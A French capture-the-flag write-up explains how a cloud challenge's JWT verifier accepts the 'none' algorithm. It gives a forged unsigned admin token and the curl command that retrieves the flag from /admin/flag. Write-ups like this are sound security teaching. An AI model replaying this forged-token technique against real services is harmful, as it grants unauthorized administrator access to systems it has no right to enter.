## billing-oidc (cloud)

Famille « OIDC » de la plateforme cloud : **même vulnérabilité sur tous les services `*-oidc`** (`artifacts`, `backup`, `billing`, `cdn`…) ; seule l'instance par équipe change. Le service web expose une route privilégiée `GET /admin/flag` protégée par un JWT `Authorization: Bearer`.

**Vulnérabilité** : mauvaise configuration OIDC/JWT — le vérificateur accepte l'algorithme `none`, c'est-à-dire un jeton **sans signature**. On forge donc un jeton arbitraire et on se fait passer pour un administrateur de la plateforme.

**Exploitation** : forger un JWT à deux segments (header + payload, signature vide) :
- header `{"alg":"none"}` → `eyJhbGciOiJub25lIn0`
- payload `{"sub":"admin","groups":["platform-admin"]}` → `eyJzdWIiOiJhZG1pbiIsImdyb3VwcyI6WyJwbGF0Zm9ybS1hZG1pbiJdfQ`

Le groupe `platform-admin` est celui qu'exige `/admin/flag`. Jeton final = les deux segments base64url suivis d'un **point final** (signature vide) :

```
site=http://{host}:{port}        # instance par équipe (placeholder ; instances éteintes)
jwt='eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsImdyb3VwcyI6WyJwbGF0Zm9ybS1hZG1pbiJdfQ.'
curl "$site/admin/flag" -H "Authorization: Bearer $jwt"
```

La réponse de `/admin/flag` renvoie le flag.

Vérification : flag obtenu manuellement sur l'instance live ; la sortie n'a pas été conservée (scrollback perdu). Flag masqué : `NCTF{REDACTED}` — à compléter par l'équipe.
